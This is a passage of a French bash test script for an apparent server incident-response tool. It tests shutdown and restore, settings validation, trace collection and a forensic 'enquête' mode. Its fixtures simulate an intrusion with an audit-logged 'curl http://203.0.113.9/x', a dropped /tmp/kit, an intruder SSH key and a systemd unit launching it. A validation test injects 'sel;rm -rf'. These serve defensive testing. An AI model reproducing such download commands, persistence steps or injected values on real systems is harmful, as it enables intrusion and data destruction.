	[ -s "$t/$f.txt" ] || ko "traces_ip : $f.txt absent ou vide"
done
rm -rf "$donnees/urgence" "$work/etat"

# pas_de_traces_ordinaires : disque, puis oui → ni traces, ni ss, ni last ; rapport sans IP.
modes_defaut
lancer 'oui\n' disque
[ -z "$(dossiers_traces)" ] || ko "pas_de_traces_ordinaires : traces écrites"
! grep -qE '^(ss|last|who) ' "$work/appels" || ko "pas_de_traces_ordinaires : ss, last ou who lancé"

# disque_prune : images de .release et .release.prev gardées (étiquetées), puis prune sans -a.
appele "docker tag ghcr.io/skoow/shhgone@$CUR shhdrop-garde:en-service" || ko "disque_prune : image en service non gardée"
appele "docker tag ghcr.io/skoow/shhgone@$PREV shhdrop-garde:precedente" || ko "disque_prune : image précédente non gardée"
appele "docker image prune -f" || ko "disque_prune : prune absent"
! grep -E 'prune.* -a|prune -a|--all' "$work/appels" || ko "disque_prune : prune -a (enlèverait la précédente)"
n_tag=$({ grep -n 'shhdrop-garde:precedente' "$work/appels" || true; } | sed -n 1p | cut -d: -f1)
n_prune=$({ grep -n 'image prune' "$work/appels" || true; } | sed -n 1p | cut -d: -f1)
if ! { [ -n "$n_tag" ] && [ -n "$n_prune" ] && [ "$n_tag" -lt "$n_prune" ]; }; then ko "disque_prune : prune avant les étiquettes"; fi
! appele "journalctl --vacuum" || ko "disque : journaux effacés (traces)"

# couper_remettre
modes_defaut
mode conteneurs marche
lancer 'oui\n' couper
if ! { appele "admin freeze" && appele "docker stop c-caddy" && appele "docker stop c-turn"; }; then ko "couper : freeze, Caddy ou relais TURN non arrêtés : $(cat "$work/appels")"; fi
appele "systemctl disable --now shhdrop-action.timer" || ko "couper : minuteur des actions non arrêté ni désactivé (M1 : il repartirait au redémarrage)"
! grep -qE '^docker (rm|container rm)|compose.* (rm|down)' "$work/appels" || ko "couper : conteneur supprimé"
appele "ss -Hltnu" || ko "couper : ports en écoute non vérifiés"
[[ $(cat "$work/etat/couper-volontaire" 2>/dev/null) =~ ^[0-9]+$ ]] || ko "couper : drapeau absent ou illisible"
[ "$code" = 0 ] || ko "couper : code $code"
dit "relais" || ko "couper : relais TURN non dit"
lancer 'oui\n' remettre
if ! { appele "--profile appels up -d --no-recreate caddy relais-turn" && appele "admin unfreeze"; }; then ko "remettre : relance (Caddy et relais) ou unfreeze absent : $(cat "$work/appels")"; fi
appele "systemctl enable --now shhdrop-action.timer" || ko "remettre : minuteur des actions non relancé ni réactivé"
[ ! -e "$work/etat/couper-volontaire" ] || ko "remettre : drapeau non effacé"
# couper_incomplet : un arrêt en échec, ou un port 80/443/3478 encore en écoute : « COUPURE
# INCOMPLÈTE », code 1, aucun drapeau.
for m in stop ecoute; do
	modes_defaut
	mode conteneurs marche
	if [ "$m" = stop ]; then mode stop echec; else mode ecoute 443; fi
	rm -rf "$work/etat"
	lancer 'oui\n' couper
	dit "COUPURE INCOMPLÈTE" || ko "couper_incomplet ($m) : non dit"
	[ "$code" = 1 ] || ko "couper_incomplet ($m) : code $code"
	[ ! -e "$work/etat/couper-volontaire" ] || ko "couper_incomplet ($m) : drapeau posé"
	! dit "Site et appels coupés" || ko "couper_incomplet ($m) : coupure annoncée"
done
modes_defaut
mode conteneurs marche

# remettre : relance en échec → drapeau gardé, code 1.
mkdir -p "$work/etat"
date +%s >"$work/etat/couper-volontaire"
mode compose echec
lancer 'oui\n' remettre
[ -f "$work/etat/couper-volontaire" ] || ko "remettre_echec : drapeau effacé malgré l'échec"
[ "$code" = 1 ] || ko "remettre_echec : code $code"
mode compose ok

# remettre : unfreeze en échec → drapeau gardé, code 1, dit.
date +%s >"$work/etat/couper-volontaire"
mode unfreeze echec
lancer 'oui\n' remettre
[ -f "$work/etat/couper-volontaire" ] || ko "remettre_unfreeze : drapeau effacé malgré l'échec"
[ "$code" = 1 ] || ko "remettre_unfreeze : code $code"
dit "unfreeze en échec" || ko "remettre_unfreeze : échec non dit"
mode unfreeze ok
rm -f "$work/etat/couper-volontaire"

# remettre_refuse : compromission notée → code 2 ; --force puis oui → passe.
mkdir -p "$donnees/urgence"
date +%s >"$donnees/urgence/compromission"
date +%s >"$work/etat/couper-volontaire"
lancer 'oui\n' remettre
[ "$code" = 2 ] || ko "remettre_refuse : code $code"
! appele "up -d" || ko "remettre_refuse : relancé malgré la compromission"
! dit "remettre --force" || ko "remettre_refuse : commande --force prête à copier"
dit "urgence.sh integrite" || ko "remettre_refuse : pas de renvoi à urgence.sh integrite"
lancer 'oui\n' remettre --force
appele "up -d --no-recreate caddy" || ko "remettre --force : pas de relance"
dit "ATTENTION" || ko "remettre --force : sans avertissement"
[ -f "$donnees/urgence/compromission" ] || ko "remettre --force : compromission effacée"
# Noté aussi hors du volume (volume fermé) : refusé de même.
rm -f "$donnees/urgence/compromission"
date +%s >"$work/etat/compromission"
lancer 'oui\n' remettre
if ! { [ "$code" = 2 ] && ! appele "up -d"; }; then ko "remettre_refuse : compromission notée hors du volume ignorée"; fi
rm -rf "$donnees/urgence" "$work/etat"

# phrase : deux saisies identiques → écrite, puis refaire ; différentes → rien.
cp "$dep/deploy/.env" "$work/env.sauve"
modes_defaut
lancer 'oui\nmon chat roux 42\nmon chat roux 42\noui\n' phrase
grep -qx "SHH_ALERTE_PHRASE='mon chat roux 42'" "$dep/deploy/.env" || ko "phrase : non écrite : $(cat "$dep/deploy/.env")"
if ! { appele "integrite refaire --attendu" && appele "phrase de reconnaissance"; }; then ko "phrase : refaire absent ou sans liste attendue"; fi
[ "$(cat "$work/attendu-vu" 2>/dev/null)" = "changé : $dep/deploy/.env" ] || ko "phrase : liste attendue « $(cat "$work/attendu-vu" 2>/dev/null) »"
[ "$(grep -n 'integrite verifier' "$work/appels" | sed -n 1p | cut -d: -f1)" = 1 ] || ko "phrase : verifier pas lancé avant d'écrire"
[ "$(stat -c %a "$dep/deploy/.env")" = 600 ] || ko "phrase : droits de .env changés"
! grep -qF "chat roux" "$work/sortie" || ko "phrase : affichée"
! grep -rqF "chat roux" "$work/rapports" || ko "phrase : dans le rapport"
lancer 'oui\nautre phrase 1\nautre phrase 2\n' phrase
grep -qx "SHH_ALERTE_PHRASE='mon chat roux 42'" "$dep/deploy/.env" || ko "phrase : remplacée malgré deux saisies différentes"
! appele "refaire" || ko "phrase : refaire malgré deux saisies différentes"
# Remplacement : une seule ligne.
lancer "oui\nchien bleu 7\nchien bleu 7\noui\n" phrase
if ! { [ "$(grep -c SHH_ALERTE_PHRASE "$dep/deploy/.env")" = 1 ] && grep -qx "SHH_ALERTE_PHRASE='chien bleu 7'" "$dep/deploy/.env"; }; then ko "phrase : remplacement : $(grep SHH_ALERTE_PHRASE "$dep/deploy/.env")"; fi
# phrase_droits : un deploy/.env lisible par d'autres comptes (0644) repasse en 0600 (alerte.sh renvoie
# ici pour ce cas).
chmod 0644 "$dep/deploy/.env"
lancer "oui\nlune verte 3\nlune verte 3\noui\n" phrase
[ "$(stat -c %a "$dep/deploy/.env")" = 600 ] || ko "phrase_droits : .env laissé en $(stat -c %a "$dep/deploy/.env")"
# I3 : droits changés : integrite.sh (vrai AIDE, test-integrite.sh « phrase_env ») rapporte
# « changé-droits : <.env> », pas « changé : » ; la liste attendue (et affichée) le dit, sinon
# refaire refuse et urgence.sh integrite trierait .env en (c).
[ "$(cat "$work/attendu-vu" 2>/dev/null)" = "changé-droits : $dep/deploy/.env" ] || ko "phrase_droits : liste attendue « $(cat "$work/attendu-vu" 2>/dev/null) »"
dit "- changé-droits : $dep/deploy/.env" || ko "phrase_droits : ligne changé-droits non affichée avant le « oui »"
lancer "oui\nl'apostrophe\nl'apostrophe\noui\n" phrase
! grep -qF "apostrophe" "$dep/deploy/.env" || ko "phrase : apostrophe acceptée (casserait deploy/.env)"
# Réécriture de deploy/.env en échec (chown ou mv) : .env inchangé, aucun temporaire laissé.
for c in CHOWN MV; do
	cp "$work/env.sauve" "$dep/deploy/.env"
	modes_defaut
	env "SHH_URGENCE_$c=exit 1" "$U" phrase <<<$'oui\nsoleil 12\nsoleil 12\noui' >"$work/sortie" 2>&1 && code=0 || code=$?
	cmp -s "$work/env.sauve" "$dep/deploy/.env" || ko "phrase_echec ($c) : deploy/.env changé"
	if find "$dep/deploy" -maxdepth 1 -name '.env.*' | grep .; then ko "phrase_echec ($c) : temporaire laissé"; fi
	[ "$code" = 1 ] || ko "phrase_echec ($c) : code $code"
done

# Autre différence déjà là : rien n'est écrit, jamais de refaire.
cp "$work/env.sauve" "$dep/deploy/.env"
mode integ c
lancer 'oui\nlune verte 9\nlune verte 9\noui\n' phrase
! grep -q SHH_ALERTE_PHRASE "$dep/deploy/.env" || ko "phrase_autre : phrase écrite malgré une autre différence"
! appele refaire || ko "phrase_autre : refaire appelé malgré une autre différence"
[ "$code" = 1 ] || ko "phrase_autre : code $code"
# Second « oui » refusé : phrase écrite, base non refaite (dit).
modes_defaut
lancer 'oui\nlune verte 9\nlune verte 9\nnon\n' phrase
! appele refaire || ko "phrase_non : refaire sans le second oui"
dit "refaire --attendu" || ko "phrase_non : suite sans --attendu (refaire en aveugle conseillé)"
cp "$work/env.sauve" "$dep/deploy/.env"
rm -rf "$donnees/urgence" "$work/etat"

# reglages : fin de la location et sélecteurs DKIM écrits dans deploy/.env, puis refaire avec
# cette seule différence ; CAA donné depuis le compte ACME de Caddy (jamais l'adresse de contact).
acme_d="$donnees/caddy/caddy/acme/acme-v02.api.letsencrypt.org-directory/users/default"
mkdir -p "$acme_d"
printf '{"status":"valid","contact":["mailto:contact-secret@exemple.test"],"location":"https://acme-v02.api.letsencrypt.org/acme/acct/123456789"}' >"$acme_d/default.json"
printf 'CLE-PRIVEE-ACME' >"$acme_d/default.key"
modes_defaut
lancer 'oui
2027-06-04
ovhmo1234567-selector1 ovhmo1234567-selector2
oui
' reglages
grep -qx 'SHH_SERVEUR_ECHEANCE=2027-06-04' "$dep/deploy/.env" || ko "reglages : échéance non écrite : $(cat "$dep/deploy/.env")"
grep -qx "SHH_ALERTE_DKIM_SELECTEURS='ovhmo1234567-selector1 ovhmo1234567-selector2'" "$dep/deploy/.env" || ko "reglages : sélecteurs non écrits"
if ! { appele "integrite refaire --attendu" && appele "réglages du bilan"; }; then ko "reglages : refaire absent ou sans liste attendue"; fi
[ "$(cat "$work/attendu-vu" 2>/dev/null)" = "changé : $dep/deploy/.env" ] || ko "reglages : liste attendue « $(cat "$work/attendu-vu" 2>/dev/null) »"
[ "$(grep -n 'integrite verifier' "$work/appels" | sed -n 1p | cut -d: -f1)" = 1 ] || ko "reglages : verifier pas lancé avant d'écrire"
dit '0 issue "letsencrypt.org; accounturi=https://acme-v02.api.letsencrypt.org/acme/acct/123456789"' || ko "reglages : CAA absent"
! grep -qF "contact-secret" "$work/sortie" || ko "reglages : adresse de contact ACME affichée"
! grep -qF "CLE-PRIVEE" "$work/sortie" || ko "reglages : clé ACME affichée"
# Entrée vide : la valeur reste ; une nouvelle remplace l'ancienne (une seule ligne).
lancer 'oui

selector9
oui
' reglages
grep -qx 'SHH_SERVEUR_ECHEANCE=2027-06-04' "$dep/deploy/.env" || ko "reglages : échéance effacée par une entrée vide"
if ! { [ "$(grep -c '^SHH_ALERTE_DKIM_SELECTEURS=' "$dep/deploy/.env")" = 1 ] && grep -qx "SHH_ALERTE_DKIM_SELECTEURS='selector9'" "$dep/deploy/.env"; }; then ko "reglages : remplacement des sélecteurs"; fi
# Valeurs refusées : rien n'est écrit, jamais de refaire.
cp "$dep/deploy/.env" "$work/env.reglages"
for e in 'oui
2027-02-30

' 'oui
27-06-04

' 'oui

sel;rm -rf
' "oui

sel'x
" 'oui


'; do
	lancer "$e" reglages
	cmp -s "$work/env.reglages" "$dep/deploy/.env" || ko "reglages_refus (« $e ») : deploy/.env changé"
	! appele refaire || ko "reglages_refus (« $e ») : refaire appelé"
done
# Autre différence déjà là : rien n'est écrit.
mode integ c
lancer 'oui
2028-01-01

oui
' reglages
cmp -s "$work/env.reglages" "$dep/deploy/.env" || ko "reglages_autre : écrit malgré une autre différence"
! appele refaire || ko "reglages_autre : refaire appelé malgré une autre différence"
# Sans compte ACME : le dit, sans CAA inventé.
rm -rf "$donnees/caddy"
modes_defaut
lancer 'non
' reglages
dit "compte ACME introuvable" || ko "reglages : compte ACME absent non dit"
! dit "accounturi=" || ko "reglages : CAA sans compte ACME"
cp "$work/env.sauve" "$dep/deploy/.env"
rm -rf "$donnees/urgence" "$work/etat"

# traces_volume_ferme : volume fermé, intégrité (c) : traces sur le disque système après un
# second « oui » (dit non chiffré), jamais de déverrouillage.
modes_defaut
mode integ c
SHH_URGENCE_MONTE='false' lancer 'oui\noui\n' volume
tv=$(find "$work/rapports" -mindepth 1 -maxdepth 1 -type d -name 'traces-*' | sed -n 1p || true)
if [ -z "$tv" ]; then ko "traces_volume_ferme : traces absentes"; else
	grep -rqF "$IP" "$tv" || ko "traces_volume_ferme : IP absente des traces"
	[ "$(stat -c %a "$tv")" = 700 ] || ko "traces_volume_ferme : dossier en $(stat -c %a "$tv")"
	! grep -rqF "SECRET-ESSAI" "$tv" || ko "traces_volume_ferme : secret écrit"
fi
dit "non chiffré" || ko "traces_volume_ferme : avertissement absent"
! appele deverrouiller || ko "traces_volume_ferme : volume déverrouillé"
# Effacées par « traces effacer », volume toujours fermé.
SHH_URGENCE_MONTE='false' lancer 'oui\n' traces effacer
[ -z "$tv" ] || [ ! -e "$tv" ] || ko "traces_volume_ferme : traces du disque système non effacées"
rm -rf "$tv" "$work/etat"
SHH_URGENCE_MONTE='false' lancer 'oui\nnon\n' volume
[ -z "$(find "$work/rapports" -mindepth 1 -maxdepth 1 -type d -name 'traces-*')" ] || ko "traces_volume_ferme : traces écrites sans le second oui"
rm -rf "$work/etat"

# deverrouiller.sh : ne remet pas le site s'il est coupé volontairement ou compromis.
garde=$(sed -n '/^audit_muet_note() {/,/^}/p; /^site_garde_coupe() {/,/^}/p' "$here/deverrouiller.sh")
if [ -z "$garde" ]; then ko "deverrouiller : site_garde_coupe absente"; else
	eval "$garde"
	# shellcheck disable=SC2034 # lue par site_garde_coupe (deverrouiller.sh)
	racine=$donnees
	mkdir -p "$work/etat"
	! SHH_ALERTE_ETAT=$work/etat site_garde_coupe || ko "deverrouiller : site gardé coupé sans raison"
	date +%s >"$work/etat/couper-volontaire"
	SHH_ALERTE_ETAT=$work/etat site_garde_coupe || ko "deverrouiller : couper-volontaire ignoré"
	rm -f "$work/etat/couper-volontaire"
	date +%s >"$work/etat/compromission"
	SHH_ALERTE_ETAT=$work/etat site_garde_coupe || ko "deverrouiller : compromission (hors volume) ignorée"
	rm -f "$work/etat/compromission"
	mkdir -p "$donnees/urgence" && date +%s >"$donnees/urgence/compromission"
	SHH_ALERTE_ETAT=$work/etat site_garde_coupe || ko "deverrouiller : compromission (volume) ignorée"
	rm -rf "$donnees/urgence" "$work/etat"
fi
n_garde=$(grep -n 'if site_garde_coupe' "$here/deverrouiller.sh" | sed -n 1p | cut -d: -f1 || true)
# shellcheck disable=SC2016 # « $rel » cherché tel quel
n_remise=$(grep -n 'deploy/deploy.sh "\$rel"' "$here/deverrouiller.sh" | sed -n 1p | cut -d: -f1 || true)
if ! { [ -n "$n_garde" ] && [ -n "$n_remise" ] && [ "$n_garde" -lt "$n_remise" ]; }; then ko "deverrouiller : garde absente ou après la remise en service"; fi

# deverrouiller.sh : copie du dépôt pas sur le commit installé (8 décembre : copie avancée à la
# 1.0.4, image 1.0.2 relancée en boucle) : pas de remise en service, avant deploy.sh.
avance=$(sed -n '/^copie_en_avance() {/,/^}/p' "$here/deverrouiller.sh")
if [ -z "$avance" ]; then ko "deverrouiller : copie_en_avance absente"; else
	(
		# shellcheck source=deploy/verrous.sh
		. "$here/verrous.sh"
		eval "$avance"
		g=$work/copie-avance
		mkdir -p "$g/deploy"
		git -C "$g" init -q
		git -C "$g" -c user.name=t -c user.email=t@t -c commit.gpgsign=false commit -q --allow-empty -m un
		c1=$(git -C "$g" rev-parse HEAD)
		git -C "$g" -c user.name=t -c user.email=t@t -c commit.gpgsign=false commit -q --allow-empty -m deux
		c2=$(git -C "$g" rev-parse HEAD)
		printf '%s\n' "$c2" >"$work/commit-installe"
		! copie_en_avance "$g" "$work/commit-installe" >/dev/null || echo "copie sur le commit installé : signalée"
		printf '%s\n' "$c1" >"$work/commit-installe"
		[ "$(copie_en_avance "$g" "$work/commit-installe")" = "$c2 $c1" ] || echo "copie en avance : non signalée"
		rm -f "$work/commit-installe"
		printf '%s\n' "$c1" >"$g/deploy/.release.commit"
		[ "$(copie_en_avance "$g" "$work/commit-installe")" = "$c2 $c1" ] || echo "sans commit installé : .release.commit non lu"
		rm -f "$g/deploy/.release.commit"
		! copie_en_avance "$g" "$work/commit-installe" >/dev/null || echo "commit installé inconnu : signalée"
	) >"$work/avance.txt" 2>&1
	[ ! -s "$work/avance.txt" ] || ko "deverrouiller : copie_en_avance : $(cat "$work/avance.txt")"
fi
# shellcheck disable=SC2016 # « $(copie_en_avance » cherché tel quel
n_avance=$(grep -n 'if avance=$(copie_en_avance' "$here/deverrouiller.sh" | sed -n 1p | cut -d: -f1 || true)
if ! { [ -n "$n_avance" ] && [ -n "$n_remise" ] && [ "$n_avance" -lt "$n_remise" ]; }; then ko "deverrouiller : copie en avance vérifiée après la remise en service"; fi

# traces_effacer : effacées après oui, et seulement les dossiers datés.
mkdir -p "$donnees/urgence/20261208-101010"
printf 'trace\n' >"$donnees/urgence/20261208-101010/reseau.txt"
date +%s >"$donnees/urgence/compromission"
lancer 'oui\n' traces effacer
[ ! -e "$donnees/urgence/20261208-101010" ] || ko "traces_effacer : traces non effacées"
[ -f "$donnees/urgence/compromission" ] || ko "traces_effacer : compromission effacée"
rm -rf "$donnees/urgence"

# --- Enquête (conception §8 bis) ----------------------------------------------------------------
# Faux système : un piège (liste SHH_PIEGES_LISTE), un compte debian, trois fichiers aux dates
# connues, un journal d'audit (une commande curl vers une IP, une ouverture du piège), une
# connexion SSH du registre avec une clé jamais vue avant la fenêtre, un outil déposé dans /tmp,
# une clé SSH et une unité systemd ajoutées.
export SHH_PIEGES_LISTE=$sys/etc/shhdrop/pieges
printf '/root/env.bak\n' >"$SHH_PIEGES_LISTE"
printf 'DB_PASSWORD=faux\n' >"$sys/root/env.bak"
printf 'debian:x:1000:1000::/home/debian:/bin/bash\n' >>"$sys/etc/passwd"
touch -d '-30 days' "$dep/deploy/.release" "$dep/deploy/.release.prev" "$dep/deploy/.release.commit"
maintenant=$(date +%s)
t1=$((maintenant - 50 * 3600)) t2=$((maintenant - 49 * 3600)) t3=$((maintenant - 48 * 3600))
t4=$((maintenant - 30 * 3600)) t5=$((maintenant - 5 * 3600)) t6=$((maintenant - 4 * 3600))
mkdir -p "$sys/usr/local/bin" "$sys/var/backups" "$sys/tmp" "$sys/run/shhdrop-audit" "$sys/home/debian/.ssh" \
	"$sys/etc/systemd/system" "$sys/var/lib/shhdrop-integrite"
printf 'a\n' >"$sys/usr/local/bin/outil-a" && touch -d "@$t1" "$sys/usr/local/bin/outil-a"
printf 'b\n' >"$sys/etc/b.conf" && touch -d "@$t4" "$sys/etc/b.conf"
printf 'c\n' >"$sys/var/backups/c.dat" && touch -d "@$t5" "$sys/var/backups/c.dat"
printf 'bruit\n' >"$sys/var/log/bruit.log" && touch -d "@$t5" "$sys/var/log/bruit.log"
# Programmes du système : l'un changé hors de toute mise à jour (dpkg.log), l'autre pendant une.
mkdir -p "$sys/usr/sbin"
printf 'x\n' >"$sys/usr/sbin/sshd-change" && touch -d "@$t4" "$sys/usr/sbin/sshd-change"
printf 'x\n' >"$sys/usr/sbin/outil-maj" && touch -d "$aujourdhui 00:00:30" "$sys/usr/sbin/outil-maj"
# Journaux de dpkg tournés (dpkg.log.1, dpkg.log.2.gz) : lus aussi ; un programme modifié pendant
# une mise à jour qui n'est que dans un journal tourné reste hors chronologie.
printf '%s upgrade rot1:amd64 1.0 1.1\n' "$(date -d "@$t4" '+%Y-%m-%d %H:%M:%S')" >"$sys/var/log/dpkg.log.1"
printf '%s upgrade rot2:amd64 2.0 2.1\n' "$(date -d "@$t5" '+%Y-%m-%d %H:%M:%S')" | gzip -c >"$sys/var/log/dpkg.log.2.gz"
printf 'x\n' >"$sys/usr/sbin/outil-rot2" && touch -d "@$((t5 + 30))" "$sys/usr/sbin/outil-rot2"
printf '#!/bin/sh\necho kit\n' >"$sys/tmp/kit" && chmod 0755 "$sys/tmp/kit"
printf 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIintrus intrus\n' >"$sys/home/debian/.ssh/authorized_keys"
printf '[Service]\nExecStart=/tmp/kit\n' >"$sys/etc/systemd/system/porte.service"
printf '%s debian SHA256:connueconnueconnueconnueconnueconnueconnue0\n%s debian SHA256:inconnueinconnueinconnueinconnueinconnue00\n' \
	$((maintenant - 20 * 86400)) "$t2" >"$sys/var/lib/shhdrop-ssh/connexions"
hex_piege=$(printf '/root/env.bak' | od -An -v -tx1 | tr -d ' \n' | tr a-f A-F)
hexa() { printf '%s' "$1" | od -An -v -tx1 | tr -d ' \n' | tr a-f A-F; }
# Arguments en hexadécimal (PROCTITLE : arguments séparés par un octet nul) : la valeur secrète doit
# en être retirée aussi.
hex_titre=$(printf 'curl\0--user\0%s:x' "$SMTP_USER" | od -An -v -tx1 | tr -d ' \n' | tr a-f A-F)
gs=$(printf '\035')
cat >"$sys/run/shhdrop-audit/audit.log" <<EOF
type=SYSCALL msg=audit($t3.123:100): arch=c000003e syscall=59 success=yes exit=0 ppid=900 pid=901 auid=1000 uid=0 gid=0 euid=0 tty=pts0 ses=4 comm="curl" exe="/usr/bin/curl" key="commande"${gs}AUID="debian" UID="root"
type=EXECVE msg=audit($t3.123:100): argc=2 a0="curl" a1="http://203.0.113.9/x"
type=PROCTITLE msg=audit($t3.123:100): proctitle=$hex_titre
type=SYSCALL msg=audit($t6.100:103): arch=c000003e syscall=59 success=yes exit=0 ppid=900 pid=903 auid=1000 uid=0 gid=0 euid=0 tty=pts0 ses=4 comm="head" exe="/usr/bin/head" key="commande"
type=EXECVE msg=audit($t6.100:103): argc=2 a0="head" a1="env.bak"
type=CWD msg=audit($t6.100:103): cwd="/root"
type=PATH msg=audit($t6.100:103): item=0 name="env.bak" inode=42 nametype=NORMAL
type=CWD msg=audit($t3.123:100): cwd="/root"
type=SYSCALL msg=audit($t6.200:101): arch=c000003e syscall=59 success=yes exit=0 ppid=900 pid=902 auid=1000 uid=0 gid=0 euid=0 tty=pts0 ses=4 comm="cat" exe="/usr/bin/cat" key="commande"
type=EXECVE msg=audit($t6.200:101): argc=2 a0="cat" a1=$hex_piege
type=PROCTITLE msg=audit($t6.200:101): proctitle=636174002F726F6F742F656E762E62616B
type=SYSCALL msg=audit($t6.300:102): arch=c000003e syscall=257 success=yes exit=3 ppid=900 pid=902 auid=1000 uid=0 gid=0 euid=0 tty=pts0 ses=4 comm="cat" exe="/usr/bin/cat" key="piege"
type=PATH msg=audit($t6.300:102): item=0 name="/root/env.bak" inode=42 nametype=NORMAL
EOF
depuis=$(date -u -d "@$((maintenant - 3 * 86400))" +%F)
trace_enquete() { dossiers_traces | sed -n 1p; }
section() { # <fichier> <n° de section 1 à 4> : ses lignes
	awk -v n="$2" '/^== (CHRONOLOGIE|PORTE D.ENTRÉE PROBABLE|CE QUE L.INTRUS A VU, PRIS, MODIFIÉ OU LANCÉ|COMMENT CORRIGER) ==$/ {k++} k == n' "$1"
}

# Arguments : --depuis <AAAA-MM-JJ> seulement.
for a in "--depuis 2026-13-45" "--depuis" "--autre" "--depuis 2026-12-01 x"; do
	# shellcheck disable=SC2086 # arguments séparés
	lancer 'oui\n' enquete $a
	[ "$code" = 64 ] || ko "enquete ($a) : code $code"
done

# enquete_lecture_seule : seul le dossier des traces (et le rapport) est écrit.
modes_defaut
rm -rf "$donnees/urgence"
touch "$work/repere"
# Dossier de travail en mémoire (/run), jamais dans TMPDIR (disque) ni sous le système lu.
TMPDIR=$sys/tmp lancer 'oui\n' enquete --depuis "$depuis"
t=$(trace_enquete)
e=$t/enquete.txt
[ -s "$e" ] || ko "enquete : enquete.txt absent ($(tail -n 5 "$work/sortie"))"
# (le volume lui-même : son dossier urgence/ y est créé.)
changes=$(find "$sys" "$dep" "$donnees" -newer "$work/repere" ! -path "$donnees" ! -path "$donnees/urgence" ! -path "$donnees/urgence/*" 2>/dev/null || true)
[ -z "$changes" ] || ko "enquete_lecture_seule : modifiés hors des traces : $changes"
[ "$(stat -c %a "$t" 2>/dev/null)" = 700 ] || ko "enquete : dossier des traces en $(stat -c %a "$t" 2>/dev/null)"
[ "$code" = 0 ] || ko "enquete : code $code (0 attendu : enquête réussie)"
if grep -qE "$ACTIONS" "$work/appels"; then ko "enquete : action lancée : $(grep -E "$ACTIONS" "$work/appels" | sed -n 1p)"; fi
# Les quatre sections, dans l'ordre.
n_sec=$(grep -E '^== (CHRONOLOGIE|PORTE D.ENTRÉE PROBABLE|CE QUE L.INTRUS A VU, PRIS, MODIFIÉ OU LANCÉ|COMMENT CORRIGER) ==$' "$e" | tr '\n' '|')
[ "$n_sec" = "== CHRONOLOGIE ==|== PORTE D'ENTRÉE PROBABLE ==|== CE QUE L'INTRUS A VU, PRIS, MODIFIÉ OU LANCÉ ==|== COMMENT CORRIGER ==|" ] ||
	ko "enquete : sections « $n_sec »"

# enquete_chronologie : fichiers, connexion SSH, commande d'auditd, dans l'ordre des heures ; IP gardée.
section "$e" 1 >"$work/chrono"
prec=0
for m in /usr/local/bin/outil-a SHA256:inconnue "curl http://203.0.113.9/x"; do
	n=$(grep -nF -- "$m" "$work/chrono" | sed -n 1p | cut -d: -f1)
	if [ -z "$n" ]; then ko "enquete_chronologie : « $m » absent"; elif [ "$n" -le "$prec" ]; then ko "enquete_chronologie : « $m » hors de l'ordre des heures"; else prec=$n; fi
done
# enquete_chrono_bruit : fichiers ordinaires (journaux, /etc/b.conf, /var/backups) hors de la
# chronologie, dans fichiers-modifies.txt avec leur heure.
# enquete_binaire : programme du système changé hors d'une mise à jour : dans la chronologie ;
# pendant une mise à jour (dpkg.log) : non.
grep -qF /usr/sbin/sshd-change "$work/chrono" || ko "enquete_binaire : programme changé hors mise à jour absent de la chronologie"
# (outil-maj : sa date de changement, ctime, est celle de la création de l'essai, hors mise à
# jour : seule sa date de modification, pendant la mise à jour, doit rester hors chronologie.)
! grep -qE 'modifié : /usr/sbin/outil-maj' "$work/chrono" || ko "enquete_binaire : programme modifié pendant une mise à jour dans la chronologie"
# enquete_dpkg_tourne : paquets des journaux tournés dans la chronologie ; fenêtre de mise à jour
# lue aussi dans dpkg.log.2.gz.
grep -qF 'dpkg upgrade rot1:amd64' "$work/chrono" || ko "enquete_dpkg_tourne : dpkg.log.1 non lu"
grep -qF 'dpkg upgrade rot2:amd64' "$work/chrono" || ko "enquete_dpkg_tourne : dpkg.log.2.gz non lu"
! grep -qE 'modifié : /usr/sbin/outil-rot2' "$work/chrono" || ko "enquete_dpkg_tourne : mise à jour d'un journal tourné ignorée"
for m in /etc/b.conf /var/backups/c.dat /var/log/bruit.log; do
	! grep -qF -- "$m" "$work/chrono" || ko "enquete_chrono_bruit : $m dans la chronologie"
done
grep -F -- "/etc/b.conf" "$t/fichiers-modifies.txt" 2>/dev/null | grep -cF "$(date -u -d "@$t4" '+%Y-%m-%d %H:%M:%S')" >/dev/null || ko "enquete_chrono_bruit : /etc/b.conf absent de fichiers-modifies.txt"
grep -qF /var/log/bruit.log "$t/fichiers-modifies.txt" 2>/dev/null || ko "enquete_chrono_bruit : bruit.log absent de fichiers-modifies.txt"
# enquete_secret_hexa : valeur secrète en hexadécimal (PROCTITLE) retirée du journal copié.
for h in "$(hexa "$SMTP_USER")" "$(hexa "$SMTP_USER" | tr A-F a-f)" "$SMTP_USER"; do
	! grep -rqF -- "$h" "$t" || ko "enquete_secret_hexa : valeur secrète ($([ "$h" = "$SMTP_USER" ] && echo texte || echo hexa)) dans les traces"
done
# enquete_enriched : séparateur du format ENRICHED (0x1d) gardé dans le journal copié.
grep -q "$gs" "$t/audit/audit.log" 2>/dev/null || ko "enquete_enriched : séparateur 0x1d retiré du journal d'audit copié"
grep -qF 203.0.113.9 "$e" || ko "enquete_chronologie : IP absente des traces"
! grep -qF 203.0.113.9 "$work/sortie" || ko "enquete : IP affichée"
r=$(dernier_rapport enquete)
if [ -z "$r" ] || grep -cF 203.0.113.9 "$r" >/dev/null; then ko "enquete : rapport absent ou avec l'IP"; fi
# Piège : ouvert, daté, toujours « piège n°1 » ; aucun chemin de piège dans les traces (noms compris).
grep -F 'piège n°1' "$e" | grep -cF "$(date -u -d "@$t6" '+%Y-%m-%d %H:%M')" >/dev/null || ko "enquete_pieges : ouverture du piège n°1 non datée"
if grep -rlaE 'env\.bak|656E762E62616B' "$t"; then ko "enquete_pieges : chemin d'un piège dans les traces"; fi
if find "$t" -name '*env.bak*' | grep .; then ko "enquete_pieges : piège copié sous son nom"; fi
if grep -qF 'env.bak' "$work/sortie" "$r"; then ko "enquete_pieges : chemin d'un piège affiché ou dans le rapport"; fi
# Journal d'audit copié (pièges masqués), secrets jamais écrits.
[ -n "$(find "$t" -path '*audit*' -type f -size +0)" ] || ko "enquete : journal d'audit non copié"
! grep -rqF "SECRET-ESSAI" "$t" || ko "enquete : secret écrit"

# enquete_persistance : clé SSH ajoutée, unité systemd nouvelle, dans la section 3.
section "$e" 3 >"$work/s3"
grep -qF /home/debian/.ssh/authorized_keys "$work/s3" || ko "enquete_persistance : authorized_keys ajoutée absente"
grep -qF /etc/systemd/system/porte.service "$work/s3" || ko "enquete_persistance : unité systemd nouvelle absente"
grep -qF "curl http://203.0.113.9/x" "$work/s3" || ko "enquete : commande lancée absente de la section 3"

